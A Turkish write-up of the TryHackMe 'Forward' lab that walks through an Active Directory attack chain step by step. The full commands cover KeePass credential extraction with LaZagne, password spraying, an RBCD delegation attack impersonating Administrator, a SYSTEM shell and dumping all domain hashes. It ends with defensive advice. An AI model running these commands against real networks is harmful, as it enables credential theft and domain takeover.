Bu writeup, TryHackMe'nin **Forward** odasını çözüyor. Oda, verilen tek bir düşük yetkili hesaptan başlayıp, bir KeePass veritabanını kurcalayarak yanal hareket ediyor ve sonunda **RBCD (Resource-Based Constrained Delegation)** istismarıyla domain'i devralıyor. [Proxy odasında](post.html?p=tryhackme-proxy) klasik constrained delegation'ı görmüştük; bu oda aynı sonuca delegation'ın **ikinci türüyle** ulaşıyor.

> Not: Bu yazı [0xb0b'un writeup'ından](https://0xb0b.gitbook.io/writeups/tryhackme/2026/forward) yararlanılarak hazırlanmıştır. Keşfedilen parolaları ve flag'leri sansürledim. Teknikler yalnızca izinli ortamlarda denenmelidir.

## Hedef

| | |
|---|---|
| Platform | TryHackMe |
| Oda | Forward |
| Hedef | DC01.ctf.local (Windows Server 2019 DC) |
| Başlangıç | `ctf.local\j.smith : JSmith@IT2024` |
| Zincir | KeePass → Password Spray → RBCD → Domain Compromise |

## 1. Keşif

Elimizde bir başlangıç hesabı var (`j.smith`). Önce port taraması:

```bash
rustscan -b 500 -a <HEDEF_IP> --top -- -sC -sV -Pn
```

Klasik DC: Kerberos, LDAP, SMB (signing açık), RDP açık. `/etc/hosts`'u hazırlayalım:

```bash
nxc smb <HEDEF_IP> -u j.smith -p 'JSmith@IT2024' --generate-hosts-file host
```

Paylaşımlara bakınca okunabilir bir `Downloads` paylaşımı var ama içinde kayda değer bir şey yok.

## 2. BloodHound ile ilk harita

```bash
bloodhound-ce.py -u 'j.smith' -p 'JSmith@IT2024' -d ctf.local -dc DC01.ctf.local -ns <HEDEF_IP> -c All --zip
```

Önemli bulgular:

- `j.smith`, **Remote Desktop Users** grubunda → DC'ye **RDP** yapabilir
- `svc.helpdesk` kerberoastable (ama kayda değer yetkisi yok — bu bir tuzak)
- `Administrator` = Domain Admin (nihai hedef)

RDP erişimi olan bir kullanıcı, makinenin üstündeki dosyalara da erişim demek.

## 3. KeePass veritabanını ele geçirme

`j.smith` ile DC'ye RDP yapıyoruz ve Documents klasöründe bir **`Database.kdbx`** (KeePass) dosyası buluyoruz. KeePass master parolasını kırmaya çalışmak yerine, **LaZagne** ile deniyoruz:

```
# LaZagne — https://github.com/AlessandroZ/LaZagne
lazagne.exe all
```

LaZagne, veritabanının **Windows kullanıcı hesabıyla (NTLM)** korunduğunu gösteriyor — yani ayrı bir master parola yok, oturum açmış kullanıcının kimliğiyle açılıyor. KeePass2 (DC'de zaten kurulu) ile `Database.kdbx`'i Windows hesabı kimlik doğrulamasıyla açıyoruz ve içinden birkaç kayıt, özellikle **`t.jones`** için kimlik bilgileri çıkıyor.

## 4. t.jones → r.williams yanal hareket

`t.jones` ile doğrulayalım:

```bash
nxc smb DC01.ctf.local -u t.jones -p '<REDACTED>' --shares
```

`t.jones`'un özel bir yetkisi yok — ama elimizdeki parolayı **yeniden kullanmayı** deneyebiliriz. Önce kullanıcı listesini çekip sonra bu parolayla spray yapıyoruz:

```bash
nxc smb DC01.ctf.local -u t.jones -p '<REDACTED>' --users
nxc smb DC01.ctf.local -u users.txt -p '<REDACTED>' --continue-on-success
```

Aynı parola **`r.williams`**'ta da tutuyor — klasik parola yeniden kullanımı. (Password spraying mantığını [AD Breaching yazısında](post.html?p=tryhackme-intro-to-ad-breaching) detaylandırmıştım.)

## 5. RBCD istismarı

BloodHound, `r.williams`'ın **DC01 üzerinde `AddAllowedToAct`** iznine sahip olduğunu gösteriyor. Bu, RBCD'nin ön koşulu: DC'nin `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute'unu yazabiliyoruz.

RBCD'nin klasik constrained delegation'dan farkı: izin **kaynak hesapta değil, hedef makinede** tanımlanır. Yani DC'ye "kim benim adıma kimi taklit edebilir" yazma yetkimiz varsa, kendi makine hesabımızı oraya yazıp onunla Administrator'ı taklit ederiz.

**Adım 1 — Kontrollü makine hesabı oluştur.** (Varsayılan olarak her kullanıcı 10 makine ekleyebilir — `ms-DS-MachineAccountQuota`.)

```bash
addcomputer.py -computer-name 'ATTACKERSYSTEM$' -computer-pass 'Pwned123@!' \
  -dc-host DC01 -domain-netbios ctf.local 'ctf.local/r.williams:<REDACTED>'
```

**Adım 2 — Delegation iznini yaz.** DC'nin ilgili attribute'una makine hesabımızı ekliyoruz:

```bash
rbcd.py -dc-ip <HEDEF_IP> -delegate-from 'ATTACKERSYSTEM$' -delegate-to 'DC01$' \
  -action 'write' 'ctf.local/r.williams:<REDACTED>'
```

Artık DC, `ATTACKERSYSTEM$`'a "başkası adına hareket etme" izni veriyor.

**Adım 3 — S4U ile Administrator bileti al:**

```bash
getST.py -spn 'cifs/DC01.ctf.local' -impersonate 'Administrator' \
  'ctf.local/ATTACKERSYSTEM$:Pwned123@!'
```

İçeride ne oluyor:

- **S4U2Self:** `ATTACKERSYSTEM$`, "Administrator adına kendime bilet ver" → DC verir (RBCD izni var).
- **S4U2Proxy:** o bileti "`cifs/DC01` servisine genişlet" → DC, makine hesabımız `msDS-AllowedToAct`'te yazdığı için onaylar.

Çıktı: `Administrator@cifs_DC01.ctf.local@CTF.LOCAL.ccache`

## 6. Domain'i devralma

```bash
export KRB5CCNAME=Administrator@cifs_DC01.ctf.local@CTF.LOCAL.ccache

smbexec.py -k -no-pass ctf.local/Administrator@DC01.ctf.local
```

DC üzerinde SYSTEM kabuğu. Flag Administrator'ın masaüstünde. Ve tüm domain hash'lerini çekiyoruz:

```bash
secretsdump.py -k -no-pass ctf.local/Administrator@DC01.ctf.local
```

## RBCD vs Constrained Delegation

İki odanın farkını netleştirmek gerekirse:

| | Constrained Delegation (Proxy) | RBCD (Forward) |
|---|---|---|
| İzin nerede? | **Kaynak** hesapta (`msDS-AllowedToDelegateTo`) | **Hedef** makinede (`msDS-AllowedToActOnBehalfOfOtherIdentity`) |
| Saldırı için gereken | Servis hesabı credential'ı | Hedef obje üzerinde WriteProperty/AddAllowedToAct |
| Araçlar | `getST.py -spn ... -impersonate` | `addcomputer.py` + `rbcd.py` + `getST.py` |

İkisi de aynı Kerberos mekanizmasına (S4U2Self + S4U2Proxy) dayanır; sadece "izni nereden alıyoruz" sorusu farklıdır.

## Sık karşılaşılan hatalar

| Hata | Sebep | Çözüm |
|---|---|---|
| `KRB_AP_ERR_SKEW` | DC ile >5dk saat farkı | `sudo ntpdate DC01.ctf.local` |
| `KDC_ERR_SVC_UNAVAILABLE` | Yanlış SPN | `findDelegation.py` ile doğru SPN'i al |
| `Permission denied: .ccache` | Root dizininde yazma yok | `cd ~` → tekrar çalıştır |
| Makine hesabı eklenemiyor | `MachineAccountQuota = 0` | GenericAll/WriteDACL olan başka bir computer hesabı kullan |

## Savunma tarafı

- **Parola yeniden kullanımını önle** — KeePass'teki `t.jones` parolası `r.williams`'ta da tutmasaydı zincir kırılırdı. Her hesaba benzersiz parola.
- **RDP erişimini kıs** — sıradan kullanıcılar DC'ye RDP yapamamalı; DC üzerinde dosya (KeePass DB) tutmak zaten riskli.
- **`MachineAccountQuota`'yı 0 yap** — kullanıcıların makine hesabı ekleyememesi RBCD'nin en kritik önkoşulunu kaldırır.
- **Delegation yazma izinlerini denetle** — `AddAllowedToAct`/`GenericWrite` gibi izinleri computer objelerinde düzenli gözden geçir (BloodHound savunmacılar için de çalışır).
- **Hassas hesapları koru** — Administrator'ı "Account is sensitive and cannot be delegated" olarak işaretle ya da Protected Users grubuna al.

## Özet

Forward, delegation istismarının RBCD tarafını gösteren temiz bir zincir: **verilen hesap → BloodHound → RDP → KeePass (LaZagne) → parola yeniden kullanımı → RBCD → DC'de SYSTEM.** Proxy ile birlikte okununca, bir pentester'ın delegation yanlış yapılandırmalarını iki ayrı açıdan nasıl sömürdüğünü net gösteriyor.
